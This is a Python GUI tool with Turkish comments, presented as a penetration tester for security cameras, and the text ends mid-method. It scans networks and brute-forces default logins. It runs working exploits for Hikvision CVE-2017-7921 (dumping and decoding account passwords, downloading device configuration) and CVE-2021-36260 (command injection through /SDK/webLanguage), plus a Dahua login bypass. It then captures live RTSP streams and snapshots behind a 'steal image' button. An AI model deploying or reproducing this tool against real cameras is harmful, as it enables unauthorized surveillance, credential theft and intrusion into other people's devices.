#!/usr/bin/env python3
"""
CryptonCamExp - Güvenlik Kamerası Sızma Testi Aracı
Yazan: Crypton

Özellikler:
  - Ağ taraması (subnet içindeki cihazları bulur, kamera portlarını test eder)
  - HTTP Basic / Digest kimlik doğrulama kaba kuvvet (yaygın şifre listesi)
  - RTSP (554) anonim erişim kontrolü
  - Hikvision CVE-2017-7921 exploit testi (yetkisiz kullanıcı listesi)
  - Hikvision CVE-2021-36260 RCE tespiti
  - Dahua arkakapı (CVE-2021-33044 / NetSurveillance) testi
  - Tkinter GUI + animasyonlu CRYPTON ASCII banner

Kullanım:  python3 crypton_cam_exp.py   (Windows/Linux uyumlu)
"""

import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext
import ipaddress
import socket
import threading
import queue
import time
import base64
import hashlib
import shutil
import os
import subprocess
import urllib.request
import urllib.error
import http.client
import ssl
import re

CREDS_FILE = "crypton_cam_results.txt"

ASCII_CRYPTON = r"""
  ____ ____ ____ ____ ____ ____ ____ 
 ||C |||R |||Y |||P |||T |||O |||N ||
 ||__|||__|||__|||__|||__|||__|||__||
 |/__\|/__\|/__\|/__\|/__\|/__\|/__\|
     C a m   E x p l o i t   T o o l
"""

GREEN_SHADES = ["#00ff41", "#39ff14", "#00c853", "#a8ff60", "#00e676", "#7CFC00"]

# Yaygın kullanılan kamera kullanıcı adı:şifre ikilileri
DEFAULT_CREDS = [
    ("admin", "admin"), ("admin", "admin1"), ("admin", "admin123"),
    ("admin", "12345"), ("admin", "123456"), ("admin", "123456789"),
    ("admin", "password"), ("admin", "pass"), ("admin", "111111"),
    ("admin", "888888"), ("admin", "666666"), ("admin", "999999"),
    ("admin", "000000"), ("admin", "1234"), ("admin", "12345678"),
    ("admin", "camera"), ("admin", "dvr25DVR"), ("admin", "password1"),
    ("admin", "qwerty"), ("admin", "abc123"), ("admin", "123123"),
    ("admin", "qwerty123"), ("admin", "1111"), ("admin", "1234567890"),
    ("admin", "9999"), ("admin", "7654321"), ("admin", "123321"),
    ("admin", "admin@123"), ("admin", "Admin123"), ("admin", "Admin"),
    ("root", "root"), ("root", "admin"), ("root", "12345"),
    ("root", "123456"), ("root", "pass"), ("root", "password"),
    ("root", "toor"), ("root", "camera"), ("root", "111111"),
    ("user", "user"), ("user", "12345"), ("user", "123456"),
    ("guest", "guest"), ("guest", "12345"), ("operator", "operator"),
    ("dvr", "dvr"), ("nvr", "nvr"), ("ubnt", "ubnt"),
    ("666666", "666666"), ("888888", "888888"),
    ("administrator", "123456"), ("administrator", "admin"),
]

# Kamera cihazlarının sık kullandığı portlar
HTTP_PORTS = [80, 8080, 81, 8004, 8899, 443]
RTSP_PORT = 554
ONVIF_PORT = 8899

# Yaygın RTSP akış yolları (markalara göre değişir)
RTSP_STREAM_PATHS = [
    "/Streaming/Channels/101",                                # Hikvision
    "/h264", "/live/ch00_0",                                  # Axis / genel
    "/cam/realmonitor?channel=1&subtype=0",                   # Dahua
    "/onvif1",                                                # ONVIF genel
    "/user=admin&password=&channel=1&stream=0.sdp",           # bazı DVR'lar
    "/1", "/stream1", "/live", "/", "/11",
]

# HTTP snapshot (tek kare görüntü) endpoint'leri
HTTP_SNAPSHOT_PATHS = [
    "/ISAPI/Streaming/channels/101/picture",        # Hikvision
    "/onvif-http/snapshot?Profile_1",               # Hikvision / ONVIF
    "/cgi-bin/snapshot.cgi?channel=1",              # Dahua / Amcrest
    "/cgi-bin/snapshot.cgi",
    "/webcapture.jpg?command=snap&channel=1",       # AVTech
    "/image/jpeg.cgi", "/snapshot.jpg", "/video.jpg",
    "/snapshot", "/mjpeg/snapshot.shtml",
]

HIK_AUTH_PARAM = "YWRtaW46"   # admin:  (base64) - CVE-2017-7921 tricki

SSL_CTX = ssl.create_default_context()
SSL_CTX.check_hostname = False
SSL_CTX.verify_mode = ssl.CERT_NONE


# ============================================================
#  AĞ / HTTP İŞLEMLERİ
# ============================================================

def tcp_port_open(ip, port, timeout=1.5):
    try:
        with socket.create_connection((ip, port), timeout=timeout):
            return True
    except (socket.timeout, OSError):
        return False


def rtsp_anon_access(ip, port=554, timeout=3.0):
    """RTSP sunucusuna kimlik doğrulamasız OPTIONS isteği atar.
    200 OK dönerse anonim erişim (kamera akışı ele geçirilebilir)."""
    try:
        with socket.create_connection((ip, port), timeout=timeout) as s:
            s.settimeout(timeout)
            req = (f"OPTIONS rtsp://{ip}:{port}/ RTSP/1.0\r\n"
                   f"CSeq: 1\r\n\r\n").encode()
            s.sendall(req)
            data = s.recv(4096).decode(errors="replace")
        if "RTSP/1.0 200" in data:
            return "anon_ok"
        if "401" in data:
            return "auth_required"
        return "other"
    except (socket.timeout, OSError):
        return "closed"


def http_get(ip, port, path="/", auth=None, headers=None, timeout=5, https=False):
    """Basit HTTP GET. auth = (kullanıcı, şifre) -> Basic header ekler."""
    url = f"http{'s' if https else ''}://{ip}:{port}{path}"
    req_headers = {"User-Agent": "CryptonCamExp/1.0"}
    if headers:
        req_headers.update(headers)
    if auth:
        token = base64.b64encode(f"{auth[0]}:{auth[1]}".encode()).decode()
        req_headers["Authorization"] = f"Basic {token}"
    try:
        req = urllib.request.Request(url, headers=req_headers)
        ctx = SSL_CTX if https else None
        resp = urllib.request.urlopen(req, timeout=timeout, context=ctx)
        return resp.getcode(), resp.read(4096).decode(errors="replace"), resp.headers
    except urllib.error.HTTPError as e:
        try:
            body = e.read(4096).decode(errors="replace")
        except Exception:
            body = ""
        return e.code, body, e.headers
    except Exception:
        return None, "", None


def http_post(ip, port, path, body, headers=None, timeout=5):
    url = f"http://{ip}:{port}{path}"
    req_headers = {"User-Agent": "CryptonCamExp/1.0",
                   "Content-Type": "application/json"}
    if headers:
        req_headers.update(headers)
    try:
        req = urllib.request.Request(url, data=body.encode(),
                                     headers=req_headers, method="POST")
        resp = urllib.request.urlopen(req, timeout=timeout)
        return resp.getcode(), resp.read(8192).decode(errors="replace")
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read(8192).decode(errors="replace")
        except Exception:
            return e.code, ""
    except Exception:
        return None, ""


# ============================================================
#  EXPLOIT TESTLERİ
# ============================================================

def exploit_hikvision_2017_7921(ip, port):
    """CVE-2017-7921: auth=YWRtaW46 (admin:) ile yetkisiz erişim."""
    code, body, _ = http_get(ip, port, "/ISAPI/Security/users?auth=YWRtaW46")
    if code == 200 and "<" in body:
        return ("CVE-2017-7921", body[:300])
    # Alternatif yol: resim/video bilgisi
    code, body, _ = http_get(ip, port,
                             "/ISAPI/System/deviceInfo?auth=YWRtaW46")
    if code == 200 and "<" in body:
        return ("CVE-2017-7921 (deviceInfo)", body[:300])
    return None


def exploit_hikvision_2021_36260(ip, port):
    """CVE-2021-36260: PUT /SDK/webLanguage -> RCE tespiti (güvenli ping)."""
    xml = ('<?xml version="1.0" encoding="UTF-8"?>'
           '<language>$(id > /webHome/crypton_test.txt)</language>')
    try:
        conn = http.client.HTTPConnection(ip, port, timeout=5)
        conn.request("PUT", "/SDK/webLanguage", body=xml,
                     headers={"Content-Type": "application/xml",
                              "User-Agent": "CryptonCamExp/1.0"})
        resp = conn.getresponse()
        conn.close()
        if resp.status == 200:
            return ("CVE-2021-36260 (RCE)", "PUT /SDK/webLanguage kabul edildi - "
                    "komut çalıştırma mümkün")
        return None
    except Exception:
        return None


def exploit_dahua_backdoor(ip, port):
    """CVE-2021-33044: Dahua/Amcrest NetSurveillance arkakapı girişi."""
    # 1) RPC2 JSON yolu (Dahua web 3.x)
    body = ('{"id":1,"method":"global.login","params":{'
            '"userName":"admin","password":"",'
            '"clientType":"NetSurveillance","loginType":"Direct"}}')
    code, resp = http_post(ip, port, "/RPC2_Login", body)
    if code == 200 and '"result"' in resp and "true" in resp.lower():
        return ("CVE-2021-33044 (Dahua backdoor)", resp[:300])
    # 2) Klasik form girişi admin/admin
    form = "username=admin&password=admin&language=en"
    code, resp = http_post(ip, port, "/login.cgi", form,
                           {"Content-Type": "application/x-www-form-urlencoded"})
    if code == 200 and ("success" in resp.lower() or "true" in resp.lower()):
        return ("Dahua varsayılan form girişi (admin/admin)", resp[:200])
    return None


def detect_brand(ip, port, https=False):
    """Başlıklardan/ana sayfadan marka tespiti."""
    code, body, hdrs = http_get(ip, port, "/", https=https)
    text = (body or "").lower()
    if hdrs:
        text += str(hdrs).lower()
    if "hikvision" in text or "webcomponents" in text \
            or "loading web application" in text \
            or "isapi/" in text:
        return "Hikvision"
    if "dahua" in text or "lechange" in text or "amcrest" in text:
        return "Dahua/Amcrest"
    if "axis" in text:
        return "Axis"
    if "foscam" in text:
        return "Foscam"
    if "tp-link" in text or "tplink" in text:
        return "TP-Link"
    if "lighttpd" in text and "openresty" not in text:
        # Gömülü web sunucusu -> kamera olabilir ama marka belirsiz
        return "Gömülü (muhtemel kamera)"
    return "Bilinmiyor"


# ============================================================
#  KABA KUVVET (BRUTE FORCE)
# ============================================================

def try_basic_and_digest(ip, port, user, pwd, path="/", https=False):
    """Basic ve Digest kimlik doğrulamasını sırayla dener."""
    # Basic
    code, _, _ = http_get(ip, port, path, auth=(user, pwd), https=https)
    if code == 200:
        return True
    # Digest (urllib handler)
    try:
        url = f"http{'s' if https else ''}://{ip}:{port}{path}"
        pm = urllib.request.HTTPPasswordMgrWithDefaultRealm()
        pm.add_password(None, url, user, pwd)
        opener = urllib.request.build_opener(
            urllib.request.HTTPDigestAuthHandler(pm))
        opener.open(url, timeout=5)
        return True
    except urllib.error.HTTPError:
        return False
    except Exception:
        return False


# ============================================================
#  İSTİSMAR / GERÇEK ERİŞİM (ACCESS)
# ============================================================

def build_rtsp_digest(user, pwd, realm, nonce, uri, method="DESCRIBE"):
    """RTSP Digest auth başlığı üretir."""
    md5 = lambda s: hashlib.md5(s.encode()).hexdigest()
    ha1 = md5(f"{user}:{realm}:{pwd}")
    ha2 = md5(f"{method}:{uri}")
    resp = md5(f"{ha1}:{nonce}:{ha2}")
    return (f'Digest username="{user}", realm="{realm}", nonce="{nonce}", '
            f'uri="{uri}", response="{resp}"')


def rtsp_request(ip, port, method, uri_path, auth_header=None, timeout=3.0):
    """RTSP isteği gönderir, başlıkları string olarak döndürür."""
    uri = f"rtsp://{ip}:{port}{uri_path}"
    req = (f"{method} {uri} RTSP/1.0\r\nCSeq: 1\r\n"
           f"User-Agent: CryptonCamExp/2.0\r\nAccept: application/sdp\r\n")
    if auth_header:
        req += f"Authorization: {auth_header}\r\n"
    req += "\r\n"
    try:
        with socket.create_connection((ip, port), timeout=timeout) as s:
            s.settimeout(timeout)
            s.sendall(req.encode())
            data = b""
            while b"\r\n\r\n" not in data:
                chunk = s.recv(4096)
                if not chunk:
                    break
                data += chunk
        return data.decode(errors="replace")
    except (socket.timeout, OSError):
        return ""


def try_rtsp_creds(ip, user=None, pwd=None, timeout=3.0):
    """Verilen hesapla (None ise anonim) çalışan RTSP akış yolunu bulur.
    Döner: (yol, auth_tipi) veya None."""
    for path in RTSP_STREAM_PATHS:
        resp = rtsp_request(ip, RTSP_PORT, "DESCRIBE", path)
        if not resp:
            continue
        status = resp.splitlines()[0] if resp else ""
        if status.startswith("RTSP/1.0 200"):
            return (path, "none")
        m = re.search(r"WWW-Authenticate:\s*(Basic|Digest)\s*([^\r\n]*)",
                      resp, re.I)
        if not m or not user:
            continue
        if m.group(1).lower() == "basic":
            tok = base64.b64encode(f"{user}:{pwd}".encode()).decode()
            authh = f"Basic {tok}"
        else:
            realm = re.search(r'realm="([^"]+)"', m.group(2))
            nonce = re.search(r'nonce="([^"]+)"', m.group(2))
            if not (realm and nonce):
                continue
            uri = f"rtsp://{ip}:{RTSP_PORT}{path}"
            authh = build_rtsp_digest(user, pwd, realm.group(1),
                                      nonce.group(1), uri)
        resp2 = rtsp_request(ip, RTSP_PORT, "DESCRIBE", path,
                             auth_header=authh)
        if resp2.splitlines() and resp2.splitlines()[0].startswith(
                "RTSP/1.0 200"):
            return (path, m.group(1).lower())
    return None


def http_download(ip, port, path, creds=None, https=False, timeout=8):
    """HTTP GET - tam gövde (snapshot/backup indirmek için).
    Basic ve Digest auth handler'ları birlikte kurulur."""
    url = f"http{'s' if https else ''}://{ip}:{port}{path}"
    handlers = []
    if https:
        handlers.append(urllib.request.HTTPSHandler(context=SSL_CTX))
    if creds:
        pm = urllib.request.HTTPPasswordMgrWithDefaultRealm()
        pm.add_password(None, url, creds[0], creds[1])
        handlers.append(urllib.request.HTTPBasicAuthHandler(pm))
        try:
            handlers.append(urllib.request.HTTPDigestAuthHandler(pm))
        except Exception:
            pass
    opener = urllib.request.build_opener(*handlers)
    req = urllib.request.Request(url, headers={"User-Agent":
                                               "CryptonCamExp/2.0"})
    try:
        resp = opener.open(req, timeout=timeout)
        return resp.getcode(), resp.read(4 * 1024 * 1024), resp.headers
    except urllib.error.HTTPError as e:
        return e.code, b"", e.headers
    except Exception:
        return None, b"", None


def hik_dump_users(ip, port):
    """CVE-2017-7921 ile kullanıcı adı/şifre listesini çeker.
    Şifreler base64 olarak döner, çözülür."""
    code, body, _ = http_get(ip, port,
                             f"/ISAPI/Security/users?auth={HIK_AUTH_PARAM}")
    creds = []
    if code == 200 and "<" in body:
        names = re.findall(r"<userName>(.*?)</userName>", body)
        pwds = re.findall(r"<password>(.*?)</password>", body)
        for u, p in zip(names, pwds):
            try:
                p = base64.b64decode(p).decode(errors="replace")
            except Exception:
                pass
            creds.append((u, p))
    return creds


def hik_config_backup(ip, port):
    """CVE-2017-7921 ile tüm cihaz konfigürasyonunu indirir (yedek)."""
    code, data, _ = http_download(
        ip, port, f"/ISAPI/System/configurationData?auth={HIK_AUTH_PARAM}")
    if code == 200 and data:
        os.makedirs("crypton_backup", exist_ok=True)
        fname = os.path.join("crypton_backup",
                             f"{ip.replace('.', '_')}_config_backup.bin")
        try:
            with open(fname, "wb") as fh:
                fh.write(data)
            return fname
        except Exception:
            pass
    return None


def fetch_http_snapshot(ip, port, creds=None, https=False, auth_param=None,
                        save_dir="crypton_snaps"):
    """Kameradan tek kare görüntü (JPEG) indirir ve kaydeder.
    Döner: kaydedilen dosya yolu veya None."""
    os.makedirs(save_dir, exist_ok=True)
    for base in HTTP_SNAPSHOT_PATHS:
        path = base
        if auth_param:
            sep = "&" if "?" in path else "?"
            path = f"{path}{sep}auth={auth_param}"
        code, data, hdrs = http_download(ip, port, path, creds=creds,
                                         https=https)
        if code == 200 and data and (
                data[:3] == b"\xff\xd8\xff" or
                (hdrs and str(hdrs.get("Content-Type", ""))
                 .startswith("image"))):
            fname = f"{ip.replace('.', '_')}_{port}_" \
                    f"{time.strftime('%H%M%S')}.jpg"
            full = os.path.join(save_dir, fname)
            with open(full, "wb") as fh:
                fh.write(data)
            return full
    return None


def rtsp_snapshot_ffmpeg(ip, path, creds=None, save_dir="crypton_snaps",
                         timeout=25):
    """RTSP akışından ffmpeg ile tek kare yakalar (Kali'de ffmpeg hazır)."""
    ffmpeg = shutil.which("ffmpeg")
    if not ffmpeg or not path:
        return None
    os.makedirs(save_dir, exist_ok=True)
    auth = f"{creds[0]}:{creds[1]}@" if creds else ""
    url = f"rtsp://{auth}{ip}:{RTSP_PORT}{path}"
    out = os.path.join(save_dir,
                       f"{ip.replace('.', '_')}_rtsp_"
                       f"{time.strftime('%H%M%S')}.jpg")
    try:
        subprocess.run([ffmpeg, "-y", "-loglevel", "error",
                        "-rtsp_transport", "tcp", "-i", url,
                        "-frames:v", "1", out],
                       timeout=timeout, stdout=subprocess.DEVNULL,
                       stderr=subprocess.DEVNULL)
    except Exception:
        return None
    if os.path.exists(out) and os.path.getsize(out) > 1000:
        return out
    return None


# ============================================================
#  GUI
# ============================================================

class CryptonCamExp:
    def __init__(self, root):
        self.root = root
        self.root.title("CryptonCamExp - Güvenlik Kamerası Sızma Testi")
        self.root.geometry("940x780")
        self.root.configure(bg="#1e1e2e")

        self.scanning = False
        self.rtsp_urls = {}      # ip -> bulunan RTSP akış URL'si
        self.setup_ui()

    # ---------------- Banner -----------------
    def build_banner(self):
        self.banner_text = "\n".join(
            ln for ln in ASCII_CRYPTON.splitlines() if ln.strip())
        self.banner_label = tk.Label(self.root, text="", justify="center",
                                     font=("Courier New", 11, "bold"),
                                     fg=GREEN_SHADES[0], bg="#1e1e2e")
        self.banner_label.pack(pady=(10, 0))
        self._reveal = 0
        self._done = False
        self._idx = 0
        self._animate()

    def _animate(self):
        if not self._done:
            self._reveal += 4
            self.banner_label.configure(text=self.banner_text[:self._reveal])
            if self._reveal >= len(self.banner_text):
                self._done = True
            self.root.after(40, self._animate)
        else:
            self._idx = (self._idx + 1) % len(GREEN_SHADES)
            self.banner_label.configure(fg=GREEN_SHADES[self._idx])
            self.root.after(600, self._animate)

    # ---------------- UI -----------------
    def setup_ui(self):
        style = ttk.Style()
        style.theme_use("clam")
        style.configure("TFrame", background="#1e1e2e")
        style.configure("TLabel", background="#1e1e2e", foreground="#cdd6f4",
                        font=("DejaVu Sans", 10))
        style.configure("TButton", background="#89b4fa", foreground="#11111b",
                        font=("DejaVu Sans", 10, "bold"))
        style.map("TButton", background=[("active", "#74c7ec")])
        style.configure("Header.TLabel", font=("DejaVu Sans", 12, "bold"),
                        foreground="#89b4fa")

        ttk.Label(self.root, text="🎥 CryptonCamExp - Güvenlik Kamerası Sızma Testi",
                  style="Header.TLabel").pack(pady=4)

        nb = ttk.Notebook(self.root)
        nb.pack(fill="both", expand=True, padx=10, pady=5)

        tab_main = ttk.Frame(nb)
        tab_log = ttk.Frame(nb)
        tab_creds = ttk.Frame(nb)
        nb.add(tab_main, text=" Tarama & Sızma ")
        nb.add(tab_log, text=" Loglar ")
        nb.add(tab_creds, text=" Sonuçlar ")

        self.build_main_tab(tab_main)
        self.build_log_tab(tab_log)
        self.build_creds_tab(tab_creds)

    def build_main_tab(self, f):
        rows = [
            ("Hedef Ağ / IP (örn: 192.168.1.0/24):", "192.168.1.0/24", "target"),
            ("HTTP Portları (virgülle):", "80,8080,81,443", "ports"),
            ("Zaman Aşımı (sn):", "2", "timeout"),
            ("Paralel İş Sayısı:", "30", "threads"),
        ]
        self.entries = {}
        for i, (label, default, key) in enumerate(rows):
            ttk.Label(f, text=label).grid(row=i, column=0, sticky="w", padx=10, pady=4)
            e = ttk.Entry(f, width=34)
            e.insert(0, default)
            e.grid(row=i, column=1, pady=4, sticky="w")
            self.entries[key] = e

        self.check_exploits = tk.BooleanVar(value=True)
        self.check_bruteforce = tk.BooleanVar(value=True)
        self.check_rtsp = tk.BooleanVar(value=True)
        ttk.Checkbutton(f, text="Exploit testleri (Hikvision/Dahua)",
                        variable=self.check_exploits).grid(
            row=4, column=0, sticky="w", padx=10)
        ttk.Checkbutton(f, text="Kaba kuvvet (varsayılan şifreler)",
                        variable=self.check_bruteforce).grid(
            row=5, column=0, sticky="w", padx=10)
        ttk.Checkbutton(f, text="RTSP (554) anonim erişim kontrolü",
                        variable=self.check_rtsp).grid(
            row=6, column=0, sticky="w", padx=10)

        btns = ttk.Frame(f)
        btns.grid(row=7, column=0, columnspan=2, pady=10)
        self.scan_btn = ttk.Button(btns, text="🔍 Cihazları Tara",
                                   command=self.start_scan)
        self.scan_btn.grid(row=0, column=0, padx=5)
        self.stop_btn = ttk.Button(btns, text="⏹ Durdur",
                                   command=self.stop_scan, state="disabled")
        self.stop_btn.grid(row=0, column=1, padx=5)
        self.access_btn = ttk.Button(btns, text="🎯 Tam Test + 📸 Görüntü Çal",
                                     command=self.grab_selected)
        self.access_btn.grid(row=0, column=2, padx=5)
        self.watch_btn = ttk.Button(btns, text="▶ Canlı İzle (VLC)",
                                    command=self.watch_selected)
        self.watch_btn.grid(row=0, column=3, padx=5)

        ttk.Label(f, text="Bulunan Kamera Cihazları:").grid(
            row=8, column=0, sticky="w", padx=10)
        cols = ("IP", "Port", "Marka", "Durum")
        self.tree = ttk.Treeview(f, columns=cols, show="headings", height=9)
        for c, w in zip(cols, (160, 90, 140, 260)):
            self.tree.heading(c, text=c)
            self.tree.column(c, width=w, anchor="w")
        self.tree.grid(row=9, column=0, columnspan=2, padx=10, pady=5, sticky="nsew")
        self.tree.bind("<Double-1>", self.on_select)

        ttk.Label(f, text="Çift tıkla → o cihaza odaklan + erişim dene; "
                          "veya satır seçip yukarıdaki butonu kullan").grid(
            row=10, column=0, sticky="w", padx=10)
        f.columnconfigure(1, weight=1)
        f.rowconfigure(9, weight=1)

    def build_log_tab(self, f):
        self.log_box = scrolledtext.ScrolledText(f, bg="#313244", fg="#a6e3a1",
                                                 font=("Courier New", 10),
                                                 state="disabled")
        self.log_box.pack(fill="both", expand=True, padx=10, pady=10)

    def build_creds_tab(self, f):
        self.creds_box = scrolledtext.ScrolledText(f, bg="#313244", fg="#f9e2af",
                                                   font=("Courier New", 10),
                                                   state="disabled")
        self.creds_box.pack(fill="both", expand=True, padx=10, pady=10)
        ttk.Button(f, text="Sonuçları Kaydet (crypton_cam_results.txt)",
                   command=self.save_results).pack(pady=5)

    # ---------------- Log / Sonuç -----------------
    def log(self, msg):
        def _app():
            self.log_box.configure(state="normal")
            self.log_box.insert("end", f"[{time.strftime('%H:%M:%S')}] {msg}\n")
            self.log_box.see("end")
            self.log_box.configure(state="disabled")
        self.root.after(0, _app)

    def add_result(self, ip, port, brand, status):
        def _app():
            self.tree.insert("", "end", values=(ip, port, brand, status))
        self.root.after(0, _app)

    def save_results(self):
        with open(CREDS_FILE, "w", encoding="utf-8") as fh:
            fh.write(self.creds_box.get("1.0", "end"))
        self.log(f"💾 Sonuçlar kaydedildi: {CREDS_FILE}")

    def on_select(self, event):
        sel = self.tree.selection()
        if not sel:
            return
        ip, port, brand, _ = self.tree.item(sel[0], "values")
        self.log(f"🎯 Odaklanıldı: {ip}:{port} ({brand}) - tam test başlıyor...")
        threading.Thread(target=self._full_test, args=(ip, port), daemon=True).start()

    # ---------------- Tarama -----------------
    def start_scan(self):
        target = self.entries["target"].get().strip()
        if not target:
            messagebox.showerror("Hata", "Hedef ağ/IP girin!")
            return
        self.scanning = True
        self.scan_btn.configure(state="disabled")
        self.stop_btn.configure(state="normal")
        threading.Thread(target=self._scan_worker, args=(target,), daemon=True).start()

    def stop_scan(self):
        self.scanning = False
        self.scan_btn.configure(state="normal")
        self.stop_btn.configure(state="disabled")
        self.log("⏹ Tarama durduruldu.")

    def _scan_worker(self, target):
        try:
            self.log(f"=== CRYPTON CAM EXP - TARAMA BAŞLIYOR: {target} ===")
            ports = []
            for p in self.entries["ports"].get().split(","):
                p = p.strip()
                if p.isdigit():
                    ports.append(int(p))
            timeout = float(self.entries["timeout"].get() or 2)
            threads = max(1, int(self.entries["threads"].get() or 50))

            try:
                net = ipaddress.ip_network(target, strict=False)
            except ValueError:
                self.log("❌ Geçersiz ağ formatı!")
                self._scan_finished()
                return

            hosts = list(net.hosts()) if net.num_addresses > 2 else [net.network_address]
            self.log(f"Ağ boyutu: {len(hosts)} IP, portlar: {ports}")

            q = queue.Queue()
            for ip in hosts:
                q.put(str(ip))

            def worker():
                while self.scanning:
                    try:
                        ip = q.get(timeout=1.0)
                    except queue.Empty:
                        break
                    try:
                        for port in ports:
                            if tcp_port_open(ip, port, timeout):
                                brand = detect_brand(ip, port,
                                                     https=(port == 443))
                                self.log(f"📡 Cihaz bulundu: {ip}:{port} ({brand})")
                                self.add_result(ip, port, brand, "Taranıyor...")
                                self._test_device(ip, port, brand)
                    finally:
                        q.task_done()

            workers = []
            for _ in range(min(threads, len(hosts) or 1)):
                t = threading.Thread(target=worker, daemon=True)
                t.start()
                workers.append(t)
            for t in workers:
                t.join()

            self.log("=== TARAMA TAMAMLANDI ===")
        except Exception as e:
            self.log(f"❌ Hata: {e}")
        finally:
            self._scan_finished()

    def _scan_finished(self):
        def _app():
            self.scanning = False
            self.scan_btn.configure(state="normal")
            self.stop_btn.configure(state="disabled")
        self.root.after(0, _app)

    # ---------------- Cihaz Testleri -----------------
    def _test_device(self, ip, port, brand):
        """Bir cihaza karşı tüm testleri çalıştırır."""
        https = (port == 443)
        creds = None

        # RTSP kontrolü (her kamerada 554'ü de dene)
        if self.check_rtsp.get():
            rt = rtsp_anon_access(ip)
            if rt == "anon_ok":
                self.add_result(ip, RTSP_PORT, brand,
                                "⚠ RTSP ANONİM ERİŞİM AÇIK!")
                self.log(f"⚠ {ip}:554 RTSP kimlik doğrulamasız açık erişim!")
            elif rt == "auth_required":
                self.log(f"ℹ {ip}:554 RTSP açık ama şifreli.")

        # Exploit testleri
        if self.check_exploits.get():
            brand = detect_brand(ip, port, https=https)
            self.log(f"🧪 {ip}:{port} exploit testleri ({brand})...")
            for fn in (exploit_hikvision_2017_7921,
                       exploit_hikvision_2021_36260,
                       exploit_dahua_backdoor):
                if not self.scanning:
                    return
                r = fn(ip, port)
                if r:
                    name, detail = r
                    self.log(f"💥 {ip}:{port} → {name} EXPLOIT ÇALIŞTI!")
                    # CVE-2017-7921: hesapları ve konfigürasyonu çek
                    if "7921" in name:
                        dumped = hik_dump_users(ip, port)
                        if dumped:
                            creds = dumped[0]
                            acc = ", ".join(f"{u}/{p}" for u, p in dumped)
                            detail += f" | Çekilen hesaplar: {acc}"
                            self.log(f"🔓 {ip} hesaplar çekildi → {acc}")
                        backup = hik_config_backup(ip, port)
                        if backup:
                            detail += f" | Konfig yedeği: {backup}"
                            self.log(f"💾 {ip} konfigürasyon yedeği alındı: "
                                     f"{backup}")
                    self.add_result(ip, port, brand, f"💥 {name}")
                    self._report_cred(ip, port, f"EXPLOIT: {name}\n{detail}")
                    self._try_access(ip, port, creds=creds,
                                     hik_auth=("7921" in name
                                               or "36260" in name))
                    return

        # Kaba kuvvet
        if self.check_bruteforce.get():
            creds = self._brute_force(ip, port, https)
            if creds:
                self._try_access(ip, port, creds=creds)

    def _brute_force(self, ip, port, https):
        """Bulgu: (user, pwd) tuple veya None döndürür."""
        # Önce şifresiz erişim: ana sayfa zaten 200 dönüyorsa HTTP auth yoktur,
        # Basic/Digest denemesi yanlış pozitif üretir -> form girişine geç.
        code, body, hdrs = http_get(ip, port, "/", https=https)
        www_auth = hdrs.get("WWW-Authenticate") if hdrs else None
        if code == 200 and not www_auth:
            self.log(f"ℹ {ip}:{port} HTTP auth yok (form/JS girişi). "
                     "Form girişi deneniyor...")
            return self._form_brute_force(ip, port, https)

        self.log(f"🔑 {ip}:{port} kaba kuvvet başlıyor ({len(DEFAULT_CREDS)} deneme)...")
        for user, pwd in DEFAULT_CREDS:
            if not self.scanning:
                return None
            if try_basic_and_digest(ip, port, user, pwd, https=https):
                msg = f"GEÇERLİ BULUNDU → {user} / {pwd}"
                self.log(f"✅ {ip}:{port} {msg}")
                self.add_result(ip, port, "Giriş", msg)
                self._report_cred(ip, port, msg)
                return (user, pwd)
        self.add_result(ip, port, "Giriş", "Varsayılan şifre tutmadı")
        self.log(f"✖ {ip}:{port} varsayılan şifrelerden hiçbiri tutmadı.")
        return None

    def _form_brute_force(self, ip, port, https):
        """Form tabanlı giriş yapan cihazlar için yaygın endpoint'leri dener."""
        form_paths = ["/login", "/api/login", "/login.cgi", "/webui/login",
                      "/form/login", "/doc/page/login.asp"]
        for user, pwd in DEFAULT_CREDS[:20]:
            if not self.scanning:
                return None
            for path in form_paths:
                body = f"username={user}&password={pwd}"
                code, resp = http_post(ip, port, path, body,
                                       {"Content-Type":
                                        "application/x-www-form-urlencoded"})
                if code in (200, 302) and ("success" in resp.lower()
                                           or "true" in resp.lower()):
                    msg = f"FORM GİRİŞİ GEÇERLİ → {user} / {pwd} ({path})"
                    self.log(f"✅ {ip}:{port} {msg}")
                    self.add_result(ip, port, "Giriş", msg)
                    self._report_cred(ip, port, msg)
                    return (user, pwd)
        return None

    # ---------------- GERÇEK ERİŞİM -----------------
    def _try_access(self, ip, port, creds=None, https=False, hik_auth=False):
        """Bulunan hesap/açık ile kameraya GERÇEK erişim sağlar:
        RTSP canlı akış URL'si + snapshot görüntüsü."""
        brand = detect_brand(ip, port, https=https)
        rtsp_path = None

        # 1) RTSP canlı akış
        if creds:
            r = try_rtsp_creds(ip, creds[0], creds[1])
        else:
            r = try_rtsp_creds(ip)
        if r:
            rtsp_path, atype = r
            if creds:
                rtsp_url = f"rtsp://{creds[0]}:{creds[1]}@{ip}:{RTSP_PORT}" \
                           f"{rtsp_path}"
            else:
                rtsp_url = f"rtsp://{ip}:{RTSP_PORT}{rtsp_path}"
            self.rtsp_urls[ip] = rtsp_url
            self.log(f"🎬 {ip} → RTSP AKIŞ ERİŞİMİ AÇIK! "
                     f"(VLC > Ağ Akışı Aç: {rtsp_url})")
            self.add_result(ip, RTSP_PORT, brand, "🎬 Canlı akış erişimi!")
            self._report_cred(ip, RTSP_PORT, f"RTSP CANLI AKIŞ: {rtsp_url}")

        # 2) Snapshot (tek kare) - önce HTTP
        auth_param = HIK_AUTH_PARAM if hik_auth else None
        snap = fetch_http_snapshot(ip, port, creds=creds, https=https,
                                   auth_param=auth_param)
        method = "HTTP"
        if not snap:
            # olmazsa RTSP + ffmpeg ile kare yakala
            snap = rtsp_snapshot_ffmpeg(ip, rtsp_path or "/Streaming/Channels/101",
                                        creds=creds)
            method = "RTSP"
        if snap:
            self.log(f"📸 {ip} kamera görüntüsü alındı ({method}) → {snap}")
            self.add_result(ip, port, brand, "📸 Görüntü alındı!")
            self._report_cred(ip, port, f"SNAPSHOT ({method}): {snap}")
            self._show_snapshot(snap)
        elif creds:
            self.log(f"ℹ {ip} görüntü alınamadı (HTTP/RTSP snapshot cevap "
                     f"vermedi).")

    def _show_snapshot(self, path):
        """Alınan görüntüyü harici görüntüleyici ile aç."""
        try:
            if os.name == "nt":
                os.startfile(path)          # noqa
            else:
                subprocess.Popen(["xdg-open", path],
                                 stdout=subprocess.DEVNULL,
                                 stderr=subprocess.DEVNULL)
        except Exception:
            pass

    def _full_test(self, ip, port):
